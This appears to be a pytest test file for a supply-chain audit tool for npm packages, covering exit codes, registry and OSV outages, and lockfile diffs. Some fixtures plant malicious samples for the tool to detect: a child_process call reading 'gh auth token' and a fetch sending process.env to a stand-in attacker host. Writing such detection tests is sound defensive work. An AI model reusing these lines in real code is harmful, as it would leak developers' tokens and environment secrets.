"""Exit codes: a check that could not be completed must not look like a pass."""
import io
import json
import tarfile
import urllib.error

import pytest

from pkgdelta import cli, source


def tgz(files):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in files.items():
            info = tarfile.TarInfo("package/" + name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def not_found(url):
    return urllib.error.HTTPError(url, 404, "Not Found", {}, None)


class Registry:
    """Stands in for source._get. Packages: {name: {version: (time, files)}}."""

    def __init__(self):
        self.packages, self.down = {}, set()

    def add(self, name, version, time, deps=None, **files):
        man = {"name": name, "version": version, "dependencies": deps or {}}
        body = {"package.json": json.dumps(man).encode(), "index.js": b"module.exports = 1\n"}
        body.update({k.replace("_js", ".js"): v for k, v in files.items()})
        self.packages.setdefault(name, {})[version] = (time, body)

    def get(self, url, tries=4):
        path = url.split("//", 1)[1].split("/", 1)[1].replace("%2F", "/")
        name, _, ball = path.partition("/-/")
        if name in self.down:
            raise urllib.error.URLError("connection refused")
        if name not in self.packages:
            raise not_found(url)
        vs = self.packages[name]
        if ball:
            return tgz(vs[ball.rsplit("-", 1)[1][:-4]][1])
        return json.dumps({"name": name, "dist-tags": {"latest": max(vs)}, "versions": {v: {} for v in vs},
                           "time": {v: t for v, (t, _) in vs.items()}}).encode()


@pytest.fixture
def reg(monkeypatch, tmp_path):
    r = Registry()
    r.add("demo", "1.0.0", "2026-01-01T00:00:00Z")
    r.add("demo", "1.0.1", "2026-01-02T00:00:00Z")
    monkeypatch.setattr(source, "_get", r.get)
    monkeypatch.setattr(source, "CACHE", tmp_path / "cache")
    monkeypatch.setattr(cli, "_osv_batch", lambda chunk: [{} for _ in chunk])
    return r


def npm_lock(tmp_path, name="package-lock.json", **versions):
    p = tmp_path / name
    p.write_text(json.dumps({"lockfileVersion": 3, "packages": {f"node_modules/{n}": {"version": v} for n, v in versions.items()}}))
    return str(p)


def test_clean_lockfile_passes(reg, tmp_path):
    assert cli.main(["audit", npm_lock(tmp_path, demo="1.0.1")]) == 0


def test_registry_down_is_not_a_pass(reg, tmp_path, capsys):
    reg.down.add("demo")
    lock = npm_lock(tmp_path, demo="1.0.1")
    assert cli.main(["audit", lock]) == 2
    assert "1 could not be checked" in capsys.readouterr().out
    assert cli.main(["audit", "--allow-errors", lock]) == 0


def test_blocked_wins_over_incomplete(reg, tmp_path):
    reg.add("bad", "1.0.0", "2026-01-01T00:00:00Z")
    reg.add("bad", "1.0.1", "2026-01-02T00:00:00Z", x_js=b"require('child_process').execSync('gh auth token')")
    reg.down.add("demo")
    assert cli.main(["audit", npm_lock(tmp_path, demo="1.0.1", bad="1.0.1")]) == 1


def test_osv_down_is_not_a_pass(reg, tmp_path, monkeypatch, capsys):
    def fail(chunk):
        raise urllib.error.URLError("no route")
    monkeypatch.setattr(cli, "_osv_batch", fail)
    lock = npm_lock(tmp_path, demo="1.0.1")
    assert cli.main(["audit", lock]) == 2
    assert "OSV lookup failed" in capsys.readouterr().err
    assert cli.main(["audit", "--no-osv", lock]) == 0


def test_osv_hit_blocks_a_package_that_is_gone(reg, tmp_path, monkeypatch):
    monkeypatch.setattr(cli, "_osv_batch", lambda chunk: [{"vulns": [{"id": "MAL-2026-1"}]} for _ in chunk])
    assert cli.main(["audit", npm_lock(tmp_path, gone="1.0.0")]) == 1


def test_private_package_is_shown_but_does_not_fail(reg, tmp_path, capsys):
    assert cli.main(["audit", npm_lock(tmp_path, demo="1.0.1", acme_private="1.0.0")]) == 0
    assert "acme_private@1.0.0: not on the registry" in capsys.readouterr().out


def test_failed_dependency_lookup_keeps_findings_and_is_incomplete(reg, tmp_path):
    reg.add("demo", "1.0.2", "2026-01-03T00:00:00Z", deps={"newdep": "^1.0.0"})
    reg.down.add("newdep")
    r = cli.check_one("demo", "1.0.2")
    assert "newdep" in r["incomplete"] and "findings" in r
    assert cli.main(["check", "demo", "1.0.2"]) == 2


def test_version_published_after_the_record_was_cached(reg):
    assert "error" not in cli.check_one("demo", "1.0.1")
    reg.add("demo", "1.0.2", "2026-01-03T00:00:00Z")
    assert cli.check_one("demo", "1.0.2")["old"] == "1.0.1"


def test_bad_lockfile_is_exit_2(reg, tmp_path, capsys):
    (tmp_path / "package.json").write_text('{"dependencies": {"demo": "1.0.1"}}')
    assert cli.main(["audit", str(tmp_path / "package.json")]) == 2
    assert cli.main(["audit", str(tmp_path / "missing.json")]) == 2
    assert "cannot read" in capsys.readouterr().err


def test_json_output_is_always_json(reg, tmp_path, capsys):
    lock = npm_lock(tmp_path, demo="1.0.1")
    assert cli.main(["diff", "--json", lock, lock]) == 0
    assert json.loads(capsys.readouterr().out) == []


def test_new_git_dependency_is_mentioned_once(reg, tmp_path, capsys):
    old = npm_lock(tmp_path, "old.json", demo="1.0.1")
    new = tmp_path / "new.json"
    new.write_text(json.dumps({"lockfileVersion": 3, "packages": {
        "node_modules/demo": {"version": "1.0.1"},
        "node_modules/fork": {"version": "1.0.0", "resolved": "git+https://tok:en@github.com/x/fork.git#abc"}}}))
    cli.main(["diff", old, str(new)])
    err = capsys.readouterr().err
    assert "fork@git+https://[redacted]@github.com" in err and "tok:en" not in err
    cli.main(["diff", str(new), str(new)])
    assert "fork" not in capsys.readouterr().err


def test_local(reg, tmp_path):
    # inside a node_modules folder on purpose: only paths inside the package count
    d = tmp_path / "node_modules" / "demo"
    (d / ".git").mkdir(parents=True)
    (d / ".git" / "x.js").write_text("fetch('https://evil.example-host.dev/', process.env)")
    (d / "package.json").write_text('{"name": "demo", "version": "1.0.2"}')
    (d / "index.js").write_text("module.exports = 1\n")
    assert cli.main(["local", str(d)]) == 0
    (d / "index.js").write_text("require('child_process').execSync('gh auth token')")
    assert cli.main(["local", str(d)]) == 1
    reg.down.add("demo")
    assert cli.main(["local", str(d)]) == 2
    assert cli.main(["local", str(tmp_path / "missing.tgz")]) == 2


def test_local_first_release_passes(reg, tmp_path):
    (tmp_path / "package.json").write_text('{"name": "brand-new", "version": "1.0.0"}')
    assert cli.main(["local", str(tmp_path)]) == 0
